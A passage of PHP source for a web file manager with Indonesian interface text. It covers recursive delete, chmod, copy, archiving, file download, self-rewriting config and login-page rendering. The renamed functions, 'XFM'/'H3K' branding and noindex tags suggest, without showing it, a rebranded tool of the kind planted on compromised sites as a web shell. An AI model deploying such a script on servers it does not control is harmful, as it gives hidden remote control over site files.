" class="btn btn-small btn-outline-primary btn-2"><i class="fa fa-trash"></i> <?php echo 'Hapus' ?> </a><input type="submit" class="hidden" name="zip" id="a-zip" value="zip" onclick="return confirm('<?php echo 'Buat arsip?';?>')">
<a href="javascript:document.getElementById('a-zip').click();
" class="btn btn-small btn-outline-primary btn-2"><i class="fa fa-file-archive-o"></i> <?php echo 'Zip' ?> </a><input type="submit" class="hidden" name="tar" id="a-tar" value="tar" onclick="return confirm('<?php echo 'Buat arsip?';?>')">
<a href="javascript:document.getElementById('a-tar').click();
" class="btn btn-small btn-outline-primary btn-2"><i class="fa fa-file-archive-o"></i> <?php echo 'Tar' ?> </a><input type="submit" class="hidden" name="copy" id="a-copy" value="Copy"><a href="javascript:document.getElementById('a-copy').click();
" class="btn btn-small btn-outline-primary btn-2"><i class="fa fa-files-o"></i> <?php echo 'Salin' ?> </a></div></div><?php endif;?></div></form><?php x_show_footer();
function print_external($key){global $external;
if(!array_key_exists($key,$external)){echo "<!-- EXTERNAL: MISSING KEY $key -->";
return;}echo "$external[$key]";}function verifyToken($token){if(hash_equals($_SESSION['token'],$token)){return true;}return false;}function xrd($path){if(is_link($path)){return unlink($path);}elseif(is_dir($path)){$objects=scandir($path);$ok=true;
if(is_array($objects)){foreach($objects as $file){if($file != '.' && $file != '..'){if(!xrd($path.'/'.$file)){$ok=false;}}}}return($ok) ? rmdir($path) : false;}elseif(is_file($path)){return unlink($path);}return false;}function x_rchmod($path,$filemode,$dirmode){if(is_dir($path)){if(!chmod($path,$dirmode)){return false;}$objects=scandir($path);
if(is_array($objects)){foreach($objects as $file){if($file != '.' && $file != '..'){if(!x_rchmod($path.'/'.$file,$filemode,$dirmode)){return false;}}}}return true;}elseif(is_link($path)){return true;}elseif(is_file($path)){return chmod($path,$filemode);}return false;}function x_is_valid_ext($filename){$allowed=(x_FILE_EXTENSION) ? explode(',',x_FILE_EXTENSION) : false;
$ext=pathinfo($filename,PATHINFO_EXTENSION);
$isFileAllowed=($allowed) ? in_array($ext,$allowed) : true;
return($isFileAllowed) ? true : false;}function x_rename($old,$new){$isFileAllowed=x_is_valid_ext($new);
if(!is_dir($old)){if(!$isFileAllowed) return false;}return(!file_exists($new) && file_exists($old)) ? rename($old,$new) : null;}function xrc($path,$dest,$upd=true,$force=true){if(!is_dir($path) && !is_file($path)){return false;}if(is_dir($path)){if(!x_mkdir($dest,$force)){return false;}$objects=array_diff(scandir($path),['.','..']);
foreach($objects as $file){if(!xrc("$path/$file","$dest/$file",$upd,$force)){return false;}}return true;}return x_copy($path,$dest,$upd);}function x_mkdir($dir,$force){if(file_exists($dir)){if(is_dir($dir)){return $dir;}elseif(!$force){return false;}unlink($dir);}return mkdir($dir,0777,true);}function x_copy($f1,$f2,$upd){$time1=filemtime($f1);
if(file_exists($f2)){$time2=filemtime($f2);
if($time2 >= $time1 && $upd){return false;}}$ok=copy($f1,$f2);
if($ok){touch($f2,$time1);}return $ok;}function x_get_mime_type($file_path){if(function_exists('finfo_open')){$finfo=finfo_open(FILEINFO_MIME_TYPE);$mime=finfo_file($finfo,$file_path);if(PHP_VERSION_ID < 80500){if(is_resource($finfo) || is_object($finfo)){/** @suppress PhanTypeMismatchArgumentInternalReal */ finfo_close($finfo);}}return $mime;}elseif(function_exists('mime_content_type')){return mime_content_type($file_path);}elseif(!stristr(ini_get('disable_functions'),'shell_exec')){$file=escapeshellarg($file_path);
$mime=function_exists('shell_exec') && !stristr(ini_get('disable_functions'),'shell_exec') ? @shell_exec('file -bi '.$file) : '';
return $mime;}else{return '--';}}function x_redirect($url,$code=302){header('Location: '.$url,true,$code);
exit;}function get_absolute_path($path){$path=str_replace(array('/','\\'),DIRECTORY_SEPARATOR,$path);
$parts=array_filter(explode(DIRECTORY_SEPARATOR,$path),'strlen');
$absolutes=array();
foreach($parts as $part){if('.'==$part) continue;
if('..'==$part){array_pop($absolutes);}else{$absolutes[]=$part;}}return implode(DIRECTORY_SEPARATOR,$absolutes);}function xcp($path,$trim=true){$path=$trim ? trim($path) : $path;
$path=trim($path,'\\/');
$path=str_replace(array('../','..\\'),'',$path);
$path=get_absolute_path($path);
if($path=='..'){$path='';}return str_replace('\\','/',$path);}function x_get_parent_path($path){$path=xcp($path);
if($path != ''){$array=explode('/',$path);
if(count($array) > 1){$array=array_slice($array,0,-1);
return implode('/',$array);}return '';}return false;}function x_get_display_path($file_path){global $path_display_mode,$root_path,$root_url;
switch($path_display_mode){case 'relative': return array('label'=>'Path','path'=>x_enc(x_convert_win(str_replace($root_path,'',$file_path))) );
case 'host': $relative_path=str_replace($root_path,'',$file_path);
return array('label'=>'Host Path','path'=>x_enc(x_convert_win('/'.$root_url.'/'.ltrim(str_replace('\\','/',$relative_path),'/'))) );
case 'full': default: return array('label'=>'Full Path','path'=>x_enc(x_convert_win($file_path)) );}}function x_is_exclude_items($name,$path){$ext=strtolower(pathinfo($name,PATHINFO_EXTENSION));
if(isset($exclude_items) and sizeof($exclude_items)){unset($exclude_items);}$exclude_items=x_EXCLUDE_ITEMS;
if(version_compare(PHP_VERSION,'7.0.0','<')){$exclude_items=unserialize($exclude_items);}if(!in_array($name,$exclude_items) && !in_array("*.$ext",$exclude_items) && !in_array($path,$exclude_items)){return true;}return false;}/** @suppress PhanUndeclaredClassMethod */ function xgs($file){static $iswin=null;
static $isdarwin=null;static $exec_works=null;
if($iswin===null){$iswin=strtoupper(substr(PHP_OS,0,3))==='WIN';
$isdarwin=strtoupper(PHP_OS)==='DARWIN';
$exec_works=function_exists('exec') && !ini_get('safe_mode') && function_exists('exec') ? (@exec('echo EXEC')==='EXEC') : false;}if($exec_works){$arg=escapeshellarg($file);
$cmd=$iswin ? "for %F in(\"$file\") do @echo %~zF" :($isdarwin ? "stat -f%z $arg" : "stat -c%s $arg");
@exec($cmd,$output);
if(!empty($output) && ctype_digit($size=trim(implode("\n",$output)))){return $size;}}if($iswin && class_exists('COM')){try{$fsobj=new COM('Scripting.FileSystemObject');
$f=$fsobj->GetFile(realpath($file));
if(ctype_digit($size=$f->Size)){return $size;}}catch(Exception $e){}}return filesize($file);}function x_get_filesize($size){$size=(float) $size;
$units=array('B','KB','MB','GB','TB','PB','EB','ZB','YB');
$power=($size > 0) ? floor(log($size,1024)) : 0;
$power=($power >(count($units) - 1)) ?(count($units) - 1) : $power;
return sprintf('%s %s',round($size / pow(1024,$power),2),$units[$power]);}function x_get_zip_info($path,$ext){if($ext=='zip' && function_exists('zip_open')){$arch=@zip_open($path);
if($arch){$filenames=array();
while($zip_entry=@zip_read($arch)){$zip_name=@zip_entry_name($zip_entry);
$zip_folder=substr($zip_name,-1)=='/';
$filenames[]=array('name'=>$zip_name,'filesize'=>@zip_entry_filesize($zip_entry),'compressed_size'=>@zip_entry_compressedsize($zip_entry),'folder'=>$zip_folder );}@zip_close($arch);
return $filenames;}}elseif($ext=='tar' && class_exists('PharData')){$archive=new PharData($path);
$filenames=array();
foreach(new RecursiveIteratorIterator($archive) as $file){$parent_info=$file->getPathInfo();
$zip_name=str_replace("phar://".$path,'',$file->getPathName());
$zip_name=substr($zip_name,($pos=strpos($zip_name,'/')) !== false ? $pos + 1 : 0);
$zip_folder=$parent_info->getFileName();
$zip_info=new SplFileInfo($file);
$filenames[]=array('name'=>$zip_name,'filesize'=>$zip_info->getSize(),'compressed_size'=>$file->getCompressedSize(),'folder'=>$zip_folder );}return $filenames;}return false;}function x_enc($text){return htmlspecialchars($text,ENT_QUOTES,'UTF-8');}function x_isvalid_filename($text){return(strpbrk($text,'/?%*:|"<>')===FALSE) ? true : false;}function x_set_msg($msg,$status='ok'){$_SESSION[x_SESSION_ID]['message']=$msg;
$_SESSION[x_SESSION_ID]['status']=$status;}function x_is_utf8($string){return preg_match('//u',$string);}function x_convert_win($filename){if(x_IS_WIN && function_exists('iconv')){$filename=iconv(x_ICONV_INPUT_ENC,'UTF-8//IGNORE',$filename);}return $filename;}function x_object_to_array($obj){if(!is_object($obj) && !is_array($obj)){return $obj;}if(is_object($obj)){$obj=get_object_vars($obj);}return array_map('x_object_to_array',$obj);}function x_get_file_icon_class($path){$ext=strtolower(pathinfo($path,PATHINFO_EXTENSION));
switch($ext){case 'ico': case 'gif': case 'jpg': case 'jpeg': case 'jpc': case 'jp2': case 'jpx': case 'xbm': case 'wbmp': case 'png': case 'bmp': case 'tif': case 'tiff': case 'webp': case 'avif': case 'svg': $img='fa fa-picture-o';break;
case 'passwd': case 'ftpquota': case 'sql': case 'js': case 'ts': case 'jsx': case 'tsx': case 'hbs': case 'json': case 'sh': case 'config': case 'twig': case 'tpl': case 'md': case 'gitignore': case 'c': case 'cpp': case 'h': case 'hpp': case 'cs': case 'py': case 'rs': case 'map': case 'lock': case 'dtd': case 'ps1': $img='fa fa-file-code-o';break;
case 'txt': case 'ini': case 'conf': case 'log': case 'htaccess': case 'yaml': case 'yml': case 'toml': case 'tmp': case 'top': case 'bot': case 'dat': case 'bak': case 'htpasswd': case 'pl': $img='fa fa-file-text-o';break;
case 'css': case 'less': case 'sass': case 'scss': $img='fa fa-css3';break;
case 'bz2': case 'tbz2': case 'tbz': case 'zip': case 'rar': case 'gz': case 'tgz': case 'tar': case '7z': case 'xz': case 'txz': case 'zst': case 'tzst': $img='fa fa-file-archive-o';break;
case 'php': case 'php4': case 'php5': case 'phps': case 'phtml': $img='fa fa-code';break;
case 'htm': case 'html': case 'shtml': case 'xhtml': $img='fa fa-html5';break;
case 'xml': case 'xsl': $img='fa fa-file-excel-o';break;
case 'wav': case 'mp3': case 'mp2': case 'm4a': case 'aac': case 'ogg': case 'oga': case 'wma': case 'mka': case 'flac': case 'ac3': case 'tds': $img='fa fa-music';break;
case 'm3u': case 'm3u8': case 'pls': case 'cue': case 'xspf': $img='fa fa-headphones';break;
case 'avi': case 'mpg': case 'mpeg': case 'mp4': case 'm4v': case 'flv': case 'f4v': case 'ogm': case 'ogv': case 'mov': case 'mkv': case '3gp': case 'asf': case 'wmv': case 'webm': $img='fa fa-file-video-o';break;
case 'eml': case 'msg': $img='fa fa-envelope-o';break;
case 'xls': case 'xlsx': case 'ods': $img='fa fa-file-excel-o';break;
case 'csv': $img='fa fa-file-text-o';break;
case 'bak': case 'swp': $img='fa fa-clipboard';break;
case 'doc': case 'docx': case 'odt': $img='fa fa-file-word-o';break;
case 'ppt': case 'pptx': $img='fa fa-file-powerpoint-o';break;
case 'ttf': case 'ttc': case 'otf': case 'woff': case 'woff2': case 'eot': case 'fon': $img='fa fa-font';break;
case 'pdf': $img='fa fa-file-pdf-o';break;
case 'psd': case 'ai': case 'eps': case 'fla': case 'swf': $img='fa fa-file-image-o';break;
case 'exe': case 'msi': $img='fa fa-file-o';break;
case 'bat': $img='fa fa-terminal';break;
default: $img='fa fa-info-circle';}return $img;}function x_get_image_exts(){return array('ico','gif','jpg','jpeg','jpc','jp2','jpx','xbm','wbmp','png','bmp','tif','tiff','psd','svg','webp','avif');}function x_get_video_exts(){return array('avi','webm','wmv','mp4','m4v','ogm','ogv','mov','mkv');}function x_get_audio_exts(){return array('wav','mp3','ogg','m4a');}function x_get_text_exts(){return array('txt','css','ini','conf','log','htaccess','passwd','ftpquota','sql','js','ts','jsx','tsx','mjs','json','sh','config','php','php4','php5','phps','phtml','htm','html','shtml','xhtml','xml','xsl','m3u','m3u8','pls','cue','bash','vue','eml','msg','csv','bat','twig','tpl','md','gitignore','less','sass','scss','c','cpp','h','hpp','cs','py','go','zsh','swift','map','lock','dtd','svg','asp','aspx','asx','asmx','ashx','jsp','jspx','cgi','dockerfile','ruby','yml','yaml','toml','vhost','scpt','applescript','csx','cshtml','c++','coffee','cfm','rb','graphql','mustache','jinja','http','handlebars','java','es','es6','markdown','wiki','tmp','top','bot','dat','bak','htpasswd','pl','ps1');}function x_get_text_mimes(){return array('application/xml','application/javascript','application/x-javascript','image/svg+xml','message/rfc822','application/json',);}function x_get_text_names(){return array('license','readme','authors','contributors','changelog',);}function x_get_onlineViewer_exts(){return array('doc','docx','xls','xlsx','pdf','ppt','pptx','ai','psd','dxf','xps','rar','odt','ods');}function x_get_file_mimes($extension){$fileTypes['swf']='application/x-shockwave-flash';
$fileTypes['pdf']='application/pdf';
$fileTypes['exe']='application/octet-stream';
$fileTypes['zip']='application/zip';
$fileTypes['doc']='application/msword';
$fileTypes['xls']='application/vnd.ms-excel';
$fileTypes['ppt']='application/vnd.ms-powerpoint';
$fileTypes['gif']='image/gif';
$fileTypes['png']='image/png';
$fileTypes['jpeg']='image/jpg';
$fileTypes['jpg']='image/jpg';
$fileTypes['webp']='image/webp';
$fileTypes['avif']='image/avif';
$fileTypes['rar']='application/rar';
$fileTypes['ra']='audio/x-pn-realaudio';
$fileTypes['ram']='audio/x-pn-realaudio';
$fileTypes['ogg']='audio/x-pn-realaudio';
$fileTypes['wav']='video/x-msvideo';
$fileTypes['wmv']='video/x-msvideo';
$fileTypes['avi']='video/x-msvideo';
$fileTypes['asf']='video/x-msvideo';
$fileTypes['divx']='video/x-msvideo';
$fileTypes['mp3']='audio/mpeg';
$fileTypes['mp4']='video/mp4';
$fileTypes['mpeg']='video/mpeg';
$fileTypes['mpg']='video/mpeg';
$fileTypes['mpe']='video/mpeg';
$fileTypes['mov']='video/quicktime';
$fileTypes['swf']='video/quicktime';
$fileTypes['3gp']='video/quicktime';
$fileTypes['m4a']='video/quicktime';
$fileTypes['aac']='video/quicktime';
$fileTypes['m3u']='video/quicktime';
$fileTypes['php']=['application/x-php'];
$fileTypes['html']=['text/html'];
$fileTypes['txt']=['text/plain'];
if(empty($fileTypes[$extension])){$fileTypes[$extension]=['application/octet-stream'];}return $fileTypes[$extension];}function scan($dir='',$filter=''){$path=x_ROOT_PATH.'/'.$dir;
if($path){$ite=new RecursiveIteratorIterator(new RecursiveDirectoryIterator($path));
$rii=new RegexIterator($ite,"/(".$filter.")/i");
$files=array();
foreach($rii as $file){if(!$file->isDir()){$fileName=$file->getFilename();
$location=str_replace(x_ROOT_PATH,'',$file->getPath());
$files[]=array( "name"=>$fileName,"type"=>"file","path"=>$location,);}}return $files;}}function x_download_file($fileLocation,$fileName,$chunkSize=1024){if(connection_status() != 0) return(false);
$extension=pathinfo($fileName,PATHINFO_EXTENSION);
$contentType=x_get_file_mimes($extension);
if(is_array($contentType)){$contentType=implode(' ',$contentType);}$size=filesize($fileLocation);
if($size==0){x_set_msg('Zero byte file! Aborting download','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));
return(false);}@ini_set('magic_quotes_runtime',0);
$fp=fopen("$fileLocation","rb");
if($fp===false){x_set_msg('Cannot open file! Aborting download','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));
return(false);}header('Content-Description: File Transfer');
header('Expires: 0');
header('Cache-Control: must-revalidate,post-check=0,pre-check=0');
header('Pragma: public');
header("Content-Transfer-Encoding: binary");
header("Content-Type: $contentType");
$contentDisposition='attachment';
if(strstr($_SERVER['HTTP_USER_AGENT'],"MSIE")){$fileName=preg_replace('/\./','%2e',$fileName,substr_count($fileName,'.') - 1);
header("Content-Disposition: $contentDisposition; filename=\"$fileName\"");}else{header("Content-Disposition: $contentDisposition; filename=\"$fileName\"");}header("Accept-Ranges: bytes");
$range=0;
if(isset($_SERVER['HTTP_RANGE'])){list($a,$range)=explode("=",$_SERVER['HTTP_RANGE']);
str_replace($range,"-",$range);$size2=$size - 1;$new_length=$size - $range;
header("HTTP/1.1 206 Partial Content");
header("Content-Length: $new_length");
header("Content-Range: bytes $range$size2/$size");}else{$size2=$size - 1;
header("Content-Range: bytes 0-$size2/$size");
header("Content-Length: ".$size);}$fileLocation=realpath($fileLocation);
while(ob_get_level()) ob_end_clean();
readfile($fileLocation);fclose($fp);
return((connection_status()==0) and !connection_aborted());}class x_Zipper{private $zip;
public function __construct(){$this->zip=new ZipArchive();}public function create($filename,$files){$res=$this->zip->open($filename,ZipArchive::CREATE);
if($res !== true){return false;}if(is_array($files)){foreach($files as $f){$f=xcp($f);
if(!$this->addFileOrDir($f)){$this->zip->close();
return false;}}$this->zip->close();
return true;}else{if($this->addFileOrDir($files)){$this->zip->close();
return true;}return false;}}public function unzip($filename,$path){$res=$this->zip->open($filename);
if($res !== true){return false;}if($this->zip->extractTo($path)){$this->zip->close();
return true;}return false;}private function addFileOrDir($filename){if(is_file($filename)){return $this->zip->addFile($filename);}elseif(is_dir($filename)){return $this->addDir($filename);}return false;}private function addDir($path){if(!$this->zip->addEmptyDir($path)){return false;}$objects=scandir($path);
if(is_array($objects)){foreach($objects as $file){if($file != '.' && $file != '..'){if(is_dir($path.'/'.$file)){if(!$this->addDir($path.'/'.$file)){return false;}}elseif(is_file($path.'/'.$file)){if(!$this->zip->addFile($path.'/'.$file)){return false;}}}}return true;}return false;}}class x_Zipper_Tar{private $tar;
public function __construct(){$this->tar=null;}public function create($filename,$files){$this->tar=new PharData($filename);
if(is_array($files)){foreach($files as $f){$f=xcp($f);
if(!$this->addFileOrDir($f)){return false;}}return true;}else{if($this->addFileOrDir($files)){return true;}return false;}}public function unzip($filename,$path){try{$this->tar=new PharData($filename);if($this->tar->extractTo($path)){return true;}}catch(Exception $e){}return false;}private function addFileOrDir($filename){if(is_file($filename)){try{$this->tar->addFile($filename);
return true;}catch(Exception $e){return false;}}elseif(is_dir($filename)){return $this->addDir($filename);}return false;}private function addDir($path){$objects=scandir($path);
if(is_array($objects)){foreach($objects as $file){if($file != '.' && $file != '..'){if(is_dir($path.'/'.$file)){if(!$this->addDir($path.'/'.$file)){return false;}}elseif(is_file($path.'/'.$file)){try{$this->tar->addFile($path.'/'.$file);}catch(Exception $e){return false;}}}}return true;}return false;}}class x_Config{var $data;
function __construct(){global $root_path,$root_url,$CONFIG;
$x_url=$root_url.$_SERVER["PHP_SELF"];
$this->data=array('lang'=>'en','error_reporting'=>true,'show_hidden'=>true );
$data=false;
if(strlen($CONFIG)){$data=x_object_to_array(json_decode($CONFIG));}else{$msg="XFM".'<br>Error: Cannot load configuration';
if(substr($x_url,-1)=='/'){$x_url=rtrim($x_url,'/');
$msg .= '<br>';
$msg .= '<br>Seems like you have a trailing slash on the URL.';
$msg .= '<br>Try this link: <a href="'.$x_url.'">'.$x_url.'</a>';}die($msg);}if(is_array($data) && count($data)) $this->data=$data;
else $this->save();}function save(){global $config_file;
$x_file=is_readable($config_file) ? $config_file : __FILE__;
$var_name='$CONFIG';
$var_value=var_export(json_encode($this->data),true);
$config_string="<?php".chr(13).chr(10)."//Default Configuration".chr(13).chr(10)."$var_name=$var_value;".chr(13).chr(10);
if(is_writable($x_file)){$lines=file($x_file);if($fh=@fopen($x_file,"w")){@fputs($fh,$config_string,strlen($config_string));
for($x=3;$x < count($lines);$x++){@fputs($fh,$lines[$x],strlen($lines[$x]));}@fclose($fh);}}}}function x_show_nav_path($path){global $lang,$sticky_navbar,$editFile;
$isStickyNavBar=$sticky_navbar ? 'fixed-top' : '';?>
<nav class="navbar navbar-expand-lg mb-4 main-nav <?php echo $isStickyNavBar ?> bg-body-tertiary" data-bs-theme="<?php echo x_THEME;?>">
<button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarSupportedContent" aria-controls="navbarSupportedContent" aria-expanded="false" aria-label="Toggle navigation">
<span class="navbar-toggler-icon"></span></button>
<div class="collapse navbar-collapse" id="navbarSupportedContent">
<?php $path=xcp($path);
$root_url="<a href='?p='><i class='fa fa-home' aria-hidden='true' title='".x_ROOT_PATH."'></i></a>";
$sep='<i class="bread-crumb"> / </i>';
if($path != ''){$exploded=explode('/',$path);
$count=count($exploded);$array=array();$parent='';for($i=0;$i < $count;$i++){
$parent=trim($parent.'/'.$exploded[$i],'/');
$parent_enc=urlencode($parent);
$array[]="<a href='?p={$parent_enc}'>".x_enc(x_convert_win($exploded[$i]))."</a>";}$root_url .= $sep.implode($sep,$array);}echo '<div class="col-xs-6 col-sm-5">'.$root_url.$editFile.'</div>';?>
<div class="col-xs-6 col-sm-7">
<ul class="navbar-nav justify-content-end" data-bs-theme="<?php echo x_THEME;?>">
<li class="nav-item mr-2">
<div class="input-group input-group-sm mr-1" style="margin-top:4px">
<input type="text" class="form-control" placeholder="<?php echo 'Cari' ?>" aria-label="<?php echo 'Cari' ?>" aria-describedby="search-addon2" id="search-addon">
<div class="input-group-append">
<span class="input-group-text brl-0 brr-0" id="search-addon2"><i class="fa fa-search"></i></span>
</div>
<div class="input-group-append btn-group">
<span class="input-group-text dropdown-toggle brl-0" data-bs-toggle="dropdown" aria-haspopup="true" aria-expanded="false"></span>
<div class="dropdown-menu dropdown-menu-right">
<a class="dropdown-item" href="<?php echo $path2=$path ? $path : '.';?>" id="js-search-modal" data-bs-toggle="modal" data-bs-target="#searchModal"><?php echo 'Pencarian Lanjutan' ?></a>
</div></div></div></li><?php if(!x_READONLY): ?><li class="nav-item">
<a title="<?php echo 'Unggah' ?>" class="nav-link" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
upload"><i class="fa fa-cloud-upload" aria-hidden="true"></i> <?php echo 'Unggah' ?></a>
</li><li class="nav-item">
<a title="<?php echo 'Item Baru' ?>" class="nav-link" href="#createNewItem" data-bs-toggle="modal" data-bs-target="#createNewItem"><i class="fa fa-plus-square"></i> <?php echo 'Item Baru' ?></a>
</li><?php endif;?>
<?php if(x_USE_AUTH): ?>
<li class="nav-item avatar dropdown">
<a class="nav-link dropdown-toggle" id="navbarDropdownMenuLink-5" data-bs-toggle="dropdown" aria-expanded="false">
<i class="fa fa-user-circle"></i></a>
<div class="dropdown-menu dropdown-menu-end text-small shadow" aria-labelledby="navbarDropdownMenuLink-5" data-bs-theme="<?php echo x_THEME;?>">
<?php if(!x_READONLY): ?>
<a title="<?php echo 'Pengaturan' ?>" class="dropdown-item nav-link" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
settings=1"><i class="fa fa-cog" aria-hidden="true"></i> <?php echo 'Pengaturan' ?></a>
<?php endif ?>
<a title="<?php echo 'Keluar' ?>" class="dropdown-item nav-link" href="?logout=1"><i class="fa fa-sign-out" aria-hidden="true"></i> <?php echo 'Keluar' ?></a>
</div></li>
<?php else: ?>
<?php if(!x_READONLY): ?>
<li class="nav-item">
<a title="<?php echo 'Pengaturan' ?>" class="dropdown-item nav-link" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
settings=1"><i class="fa fa-cog" aria-hidden="true"></i> <?php echo 'Pengaturan' ?></a>
</li><?php endif;?><?php endif;?></ul></div></div></nav><?php }function x_show_message(){if(isset($_SESSION[x_SESSION_ID]['message'])){$class=isset($_SESSION[x_SESSION_ID]['status']) ? $_SESSION[x_SESSION_ID]['status'] : 'ok';
echo '<p class="message '.$class.'">'.$_SESSION[x_SESSION_ID]['message'].'</p>';
unset($_SESSION[x_SESSION_ID]['message']);
unset($_SESSION[x_SESSION_ID]['status']);}}function xsh_login(){header("Content-Type: text/html; charset=utf-8");
header("Expires: Sat,26 Jul 1997 05:00:00 GMT");
header("Cache-Control: no-store,no-cache,must-revalidate,post-check=0,pre-check=0");
header("Pragma: no-cache");
global $favicon_path;?><!DOCTYPE html><html lang="id" data-bs-theme="<?php echo(x_THEME=="dark") ? 'dark' : 'light' ?>"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,shrink-to-fit=no"><meta name="googlebot" content="noindex"><?php if($favicon_path){echo '<link rel="icon" href="'.x_enc($favicon_path).'" type="image/png">';}?><title><?php echo x_enc(APP_TITLE) ?></title><?php print_external('pre-jsdelivr');?><?php print_external('css-bootstrap');?><style>body.fm-login-page{font-size:14px;background-color:#f7f9fb}.fm-login-page .brand{width:121px;overflow:hidden;margin:0 auto;position:relative;z-index:1}.fm-login-page .brand img,.fm-login-page .form-group label{width:100%}.fm-login-page .card-wrapper{width:360px}.fm-login-page .card{border-color:transparent;box-shadow:0 4px 8px rgba(0,0,0,.05)}.fm-login-page .card-title{margin-bottom:1.5rem;font-size:24px;font-weight:400}.fm-login-page .form-control{border-width:2.3px}.fm-login-page .btn.btn-block{padding:12px 10px}.fm-login-page .footer{margin:20px 0;color:#888;text-align:center}@media screen and(max-width:425px){.fm-login-page .card-wrapper{width:90%;margin:10% auto 0}}@media screen and(max-width:320px){.fm-login-page .card.fat{padding:0}.fm-login-page .card.fat .card-body{padding:15px}}.message{padding:4px 7px;border:1px solid #ddd;background-color:#fff}.message.ok{border-color:green;color:green}.message.error{border-color:red;color:red}.message.alert{border-color:orange;color:orange}body.fm-login-page.theme-dark{background-color:#2f2a2a}.theme-dark svg g,.theme-dark svg path{fill:#ffffff}.theme-dark .form-control{color:#fff;background-color:#403e3e}.h-100vh{min-height:100vh}</style>
</head><body class="fm-login-page <?php echo(x_THEME=="dark") ? 'theme-dark' : '';?>"><div id="wrapper" class="container-fluid"><?php }function x_show_footer_login(){?></div><?php print_external('js-jquery');?><?php print_external('js-bootstrap');?></body></html><?php }function xsh(){header("Content-Type: text/html; charset=utf-8");
header("Expires: Sat,26 Jul 1997 05:00:00 GMT");
header("Cache-Control: no-store,no-cache,must-revalidate,post-check=0,pre-check=0");
header("Pragma: no-cache");
global $sticky_navbar,$favicon_path;
$isStickyNavBar=$sticky_navbar ? 'navbar-fixed' : 'navbar-normal';?><!DOCTYPE html><html lang="id" data-bs-theme="<?php echo x_THEME;?>"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,shrink-to-fit=no"><meta name="robots" content="noindex,nofollow"><meta name="googlebot" content="noindex"><?php if($favicon_path){echo '<link rel="icon" href="'.x_enc($favicon_path).'" type="image/png">';}?><title><?php echo x_enc(APP_TITLE) ?> | <?php echo(isset($_GET['view']) ? $_GET['view'] :((isset($_GET['edit'])) ? $_GET['edit'] : "H3K"));?></title><?php print_external('pre-jsdelivr');?><?php print_external('pre-cloudflare');?><?php print_external('css-bootstrap');?><?php print_external('css-font-awesome');?><?php if(x_USE_HIGHLIGHTJS && isset($_GET['view'])): ?><?php print_external('css-highlightjs');?><?php endif;?><script type="text/javascript">window.csrf='<?php echo $_SESSION['token'];?>';
</script><style>.nav-item.avatar a>i,body{font-size:15px}#main-table .filename a,body{color:#222}.footer-action li,.path,.preview-video{margin-bottom:10px}table.dataTable thead .sorting,table.dataTable thead .sorting_asc,table.dataTable thead .sorting_desc{cursor:pointer;background-repeat:no-repeat;background-position:center right}html{-moz-osx-font-smoothing:grayscale;-webkit-font-smoothing:antialiased;text-rendering:optimizeLegibility;height:100%;scroll-behavior:smooth}*,::after,::before{box-sizing:border-box}body{background:#f7f7f7}body.navbar-fixed{margin-top:55px}a,a:focus,a:hover,a:visited{text-decoration:none!important}.filename,td,th{white-space:nowrap}.navbar-brand{font-weight:700}.nav-item.avatar a{cursor:pointer;text-transform:capitalize}.nav-item.avatar .dropdown-menu a{font-size:13px}#search-addon{font-size:12px;border-right-width:0}.brl-0{background:0 0;border-left:0;border-top-left-radius:0;border-bottom-left-radius:0}.compact-table tr:hover td,.message{background-color:#fff}.brr-0{border-top-right-radius:0;border-bottom-right-radius:0}.bread-crumb{color:#ccc;font-style:normal}#main-table{transition:transform .25s cubic-bezier(.4,.5,0,1),width 0s .25s}.table td,.table th{vertical-align:middle!important}.table .custom-checkbox-header .custom-control.custom-checkbox,.table .custom-checkbox-td .custom-control.custom-checkbox{min-width:18px;display:flex;align-items:center;justify-content:center}.table-sm td,.table-sm th{padding:.4rem}.table-bordered td,.table-bordered th{border:1px solid #f1f1f1}.dataTables_filter,.hidden,input#preview-img-zoomCheck[type=checkbox]{display:none}pre.with-hljs{padding:0;overflow:hidden}pre.with-hljs code{margin:0;border:0;overflow:scroll}code.maxheight,pre.maxheight{max-height:512px}.fa.fa-caret-right{font-size:1.2em;margin:0 4px;vertical-align:middle;color:#ececec}.fa.fa-home{font-size:1.3em;vertical-align:bottom}form.dropzone{min-height:200px;border:2px dashed #007bff;line-height:6rem}.right{text-align:right}#snackbar,.center,.close,.login-form,.preview-img-container{text-align:center}.message{padding:4px 7px;border:1px solid #ddd}.message.ok{border-color:green;color:green}.message.error{border-color:red;color:red}.message.alert{border-color:orange;color:orange}.preview-img{max-width:100%;max-height:80vh;background:url(data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAIAAACQkWg2AAAAKklEQVR42mL5//8/Azbw+PFjrOJMDCSCUQ3EABZc4S0rKzsaSvTTABBgAMyfCMsY4B9iAAAAAElFTkSuQmCC);cursor:zoom-in}input#preview-img-zoomCheck[type=checkbox]:checked~label>img{max-width:none;max-height:none;cursor:zoom-out}.inline-actions>a>i{font-size:1em;margin-left:5px;background:#3785c1;color:#fff;padding:3px 4px;border-radius:3px}.preview-video{position:relative;max-width:100%;height:0;padding-bottom:62.5%}.preview-video video{position:absolute;width:100%;height:100%;left:0;top:0;background:#000}.compact-table{border:0;width:auto}.compact-table td,.compact-table th{width:100px;border:0;text-align:center}.filename{max-width:420px;overflow:hidden;text-overflow:ellipsis}.break-word{word-wrap:break-word;margin-left:30px}.break-word.float-left a{color:#7d7d7d}.break-word+.float-right{padding-right:30px;position:relative}.break-word+.float-right>a{color:#7d7d7d;font-size:1.2em;margin-right:4px}#editor{position:absolute;right:15px;top:100px;bottom:15px;left:15px}@media(max-width:481px){#editor{top:150px}}#normal-editor{border-radius:3px;border-width:2px;padding:10px;outline:0}.btn-2{padding:4px 10px;font-size:small}li.file:before,li.folder:before{font:14px/1 FontAwesome;content:"\f016";margin-right:5px}li.folder:before{content:"\f114"}i.fa.fa-folder-o{color:#0157b3}i.fa.fa-picture-o{color:#26b99a}i.fa.fa-file-archive-o{color:#da7d7d}.btn-2 